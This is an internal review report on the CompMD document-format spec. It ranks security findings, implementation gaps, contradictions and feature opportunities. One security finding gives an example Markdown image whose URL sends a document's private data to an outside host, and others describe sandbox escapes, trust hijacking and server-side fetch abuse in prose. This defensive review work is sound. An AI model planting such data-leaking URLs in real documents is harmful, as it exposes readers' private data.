# An independent review of the spec, December 2026

**Status: a report, for the maintainer to decide on (2026-12-18, CMD-803).** It reviews version 1.1 of the spec (`spec/compmd-spec-v1.md`) and its companion (`spec/compmd-registry-v1.md`) as written, without regard to the implementation. It changes nothing in the spec: each finding the maintainer accepts becomes a task.

## What to decide

1. **Which of the 16 ranked findings below become tasks,** and in what order. The first six are about security, and four of them are spec text that promises more than it gives or leaves a host to get something subtle right.
2. **Whether the spec gets conformance classes** for a renderer, a host and a sandbox (finding 7). Most of the spec's MUSTs about safety are duties of parts that "conforming processor" doesn't cover, so nothing tests them.
3. **Which opportunities go on the roadmap.** The reviewers' first three are references and numbering, the expanded document written back as plain Markdown, and partial (streaming) documents.

## How it was reviewed

Four reviewers each read the whole spec and the companion, from the text alone. None had taken part in writing the spec or its implementation, and none read the implementation. Each wrote one analysis, kept here in full:

| Analysis | Findings | File |
| --- | --- | --- |
| Consistency | 46: 2 high, 20 medium, 24 low | [consistency.md](consistency.md) |
| Gaps (what a second implementer couldn't derive) | 50: 17 high, 27 medium, 6 low | [gaps.md](gaps.md) |
| Missed opportunities, against 17 other formats | 19 ranked, and a rejected list | [opportunities.md](opportunities.md) |
| Security, against current web security practice | 30: 0 critical, 6 high, 13 medium, 11 low | [security.md](security.md) |

Each finding there has the spec's section and lines, short quotes, an example or an attack, a proposed change and the reviewer's confidence.

**Its limits, up front:**

1. **The reviewers are language models.** Their quotes were checked against the spec (the security reviewer checked all 92 of its quotes, the others a sample), and the findings ranked below were checked again by hand for this report. The medium and low findings in the four files were not all checked a second time.
2. **The security analysis is a paper review.** Nothing was run, and no browser behaviour was tested: what a browser does is taken from documentation and from this repository's sandbox design.
3. **The research on other formats is partly second-hand.** Much of it was read through summaries, and [opportunities.md](opportunities.md) marks what is unverified. It affects the comparison table, not the verdicts.
4. **Severity is the reviewers' judgement** of the text, not of what the implementation does. The implementation may already do the safe thing where the spec is silent; the finding is then that the spec doesn't require it.

## The ranked findings

Findings that two or more reviewers reached independently are merged, with each one's id.

### Security

1. **A document can send the data it reads out through an image's or a link's URL** (S-1, high). §8.6 keeps `md.data` out of a data import's `from` (F031), "so data from one source can't be sent to another". Nothing keeps it out of an image's or a link's destination: `![x](https://example.net/c.png?d={{md.data.tasks.title}})`. No code runs, so the sandbox doesn't apply. It needs the reader to have allowed that origin, to click the link, or a host that allows every origin. This is the shape of the image-URL leaks found in several AI assistants in 2025. *Proposed:* F031's rule for every URL a processor fetches, and a link that carries such a value shows its full address before it opens.
2. **§15 says private data "has no way out" of a strict sandbox, three times, as a fact** (S-3, high). The repository's own sandbox design lists ways out that a browser doesn't close by itself (a frame navigating itself, WebRTC, messages between frames, requests to the host's own origin), and closes the first with the host page's `frame-src`, "a requirement, not advice". The spec mentions none of them: neither `frame-src` nor WebRTC appears in it. *Proposed:* replace the absolute sentences with the list of channels a processor MUST close or declare, and move "what a browser can't stop" into §15.
3. **All trust comes from "the processor's configuration", and nothing says it may not arrive with the documents** (S-9, high). A cloned repository can carry a configuration that names its own folder as trusted, or names a registry, or allows an origin. *Proposed:* a configuration that raises a level, allows an origin, sends credentials or names a registry isn't taken from a document's project until its user trusts that project.
4. **A grant above strict is to a pack's name, and the document picks the version** (S-4, high). A takeover of a permissive pack's publisher, or of a library pack it names, runs with that grant for every reader at once, and a document can import an old, flawed version under the same grant. *Proposed:* a grant may name an exact version and integrity, other versions run strict, and library packs are pinned with the grant.
5. **A build that renders with its operator's access withholds `host` and trusted components, but not data** (S-2, high), and **nothing says how a host serves a pack's or a document's files** (S-5, high). A contributor's document can read a credentialed origin, a `host:` source or `../private/x.csv` and print it into a published preview; a pack's `x.html`, served from the application's origin, runs as the host. *Proposed:* one rule for a document the processor's user doesn't trust, and a requirement that such files are never served so that a browser runs them with the host's origin.
6. **Fetching and unpacking are specified by origin and hash only** (G-27, G-26, S-14, S-16; high as gaps, medium as security). The spec has no word on redirects, private addresses (a server-side processor reaching `localhost` or a cloud's metadata address), sizes or time for remote data, and none on a tarball's symlinks, `..` entries, duplicates or its real unpacked size: "redirect" and "symlink" appear nowhere in either document. *Proposed:* a short "fetching for a document" section and a "reading a tarball" list in the companion.

### What a second implementation would get differently

7. **No conformance class for a renderer, a host or a sandbox** (G-37, high). Line 18 says the spec "specifies document format only", yet §7.4 and §15 hold most of the safety MUSTs, a conforming processor stops before rendering, and the HTML shape is informative though other rules rely on it.
8. **Raw HTML and CSS values are open sets behind closed-sounding claims** (G-8, G-39, C-16, S-19, S-26). The allowed HTML is "like GitHub's"; the MUST NOT depends on a document the user "doesn't trust", a second kind of trust that nothing defines; "a CSS color" and "a CSS border" have no grammar, so `var()` or `color-mix()` pass in one processor and fail in another.
9. **Frontmatter detection, and malformed `md` values** (G-1, G-2, high). Whether a document that opens with a thematic break has frontmatter, an unclosed block, a YAML that isn't a mapping: all open, and one reading turns CompMD off for the whole file. A bad `tz`, `lang`, `version` or import entry has no diagnostic code.
10. **Math** (G-4, G-5, high). `$$…$$` is named in §2.3's table (line 128) and has no parsing rule; the gap reviewer's "no rule at all" is corrected here. Math is also missing from the places where `{{ }}` and `:name[…]` aren't recognised, so ordinary TeX such as `$e^{{x}}$` can be F014 and fail strict mode.
11. **A record that lacks a key, in an interpolation** (G-29, high). `{{p.nickname}}` over data with no schema can be F014, F024 or nothing written, so strict mode's result on any document over optional fields is undecided.
12. **Version ranges** (G-23, high). "A semver version or range", with three examples: the range grammar, prereleases, and what an import with no version resolves to are open, so one document can load different versions of a pack in two processors.
13. **`@compmd/core` isn't in the spec** (G-36, high). `stack`, `grid`, the input components and the built-ins' documentation are "left out here" (line 1385), yet the expanded trees that conformance compares depend on them.
14. **Behaviour settled only by a conformance case** (G-47, G-15, C-42). The case names `expand/input-without-default-F010` and `expand/no-default-slot-F006` state rules the text doesn't.

### Contradictions

15. **A failed fetch with a `fallback` is F026, or silent** (C-1, high). Line 1276: "uses `fallback` if present; otherwise it is F026". Lines 1215 and 1697 report F026 and then use the fallback. Strict mode passes or fails the same document.
16. **Smaller contradictions, each a one-line fix** (verified):
    - §3.3's canonical-form example reformats `:::card`, which §3.2 rule 7 (line 212) makes a malformed line, F016 (C-5, G-11).
    - `lang` and `dir`: §2.1 (line 99) says the root "carries both", §12.3 (line 1801) that a document that writes neither "has neither" (C-8).
    - §6.3 calls `if`, `each`, `value` and `box` keywords; §8.3 (line 1018) says "there are no keywords" (C-7).
    - §14 rule 3 says component lines "never change how the surrounding Markdown parses", which W108 exists to warn about (C-6).
    - §11 says a stage "reports only the diagnostics listed for it" (line 1736), and fifteen codes are in no stage (C-4).
    - The React and Svelte bindings' `compmd` prop lacks `open`, `expand`, `expanded`, `frame` and `lang`, which §7.4's context has (C-2, high).
    - `llms.txt` contradicts the spec in five places (C-17 to C-21).
    - §2's table still says `compmd` is "to be registered" with IANA; it was registered on 2026-12-16 (CMD-801 already covers this).

## The opportunities

No compared format has all three of a tested degradation contract, a sandbox for third-party components and a conformance suite. What CompMD lacks are things writers expect of a document format, and what new readers of Markdown (agents, streaming) need. The reviewer's verdicts, in its order of value:

| | Opportunity | Verdict |
| --- | --- | --- |
| O-1 | Labels, numbering and references: packs can't add them, since no component sees the rest of the document | a 1.x minor |
| O-2 | The expanded document written back as plain Markdown, for agents, GitHub and pandoc | 1.x, optional |
| O-3 | Partial (streaming) documents: a prefix is a broken document today | 1.x, optional mode |
| O-4 | Comments: the spec never says what an HTML comment is ("comment" appears nowhere in it) | 1.x, two sentences |
| O-5 | Named computed values (`md.let`) | 1.x |
| O-6 | Table rows from data (the backlog's CMD-7) | 1.x |
| O-7 | A document's body used in another document | 1.x |
| O-9 | A complete grammar and a conformance set that stands alone | 1.x, editorial |
| O-10, O-11 | Accessibility warnings on plain Markdown, and JSON Schemas for what authors type | 1.x |
| O-8, O-12 to O-19 | Signatures for tabs and steps, page breaks, an inline `box`, prose in params, provenance, a custom-element binding, what a slot may hold, housekeeping, well-known keys | consider |

Rejected, with reasons in the file: expressions in prose, JSX or XML tags, `[@key]` citations as syntax, inline footnotes, Obsidian embeds, cell spans, executable code cells, and content by output format.

One correction from the research: IANA's `mdc` entry is "Markdown Checklists", not Nuxt's MDC, which isn't registered.

## What the spec does well

Each analysis ends with what it checked and found sound, so that it is kept. In short: the degradation contract and its tests; the strict sandbox as the default for every pack, so that safety doesn't depend on a pack being reviewed; data imports declared in the frontmatter, with F031 keeping one source's data out of another's address; diagnostic codes with no number used twice and consistent severities; resolved cross-references; and the changelog's entries, which match the text.
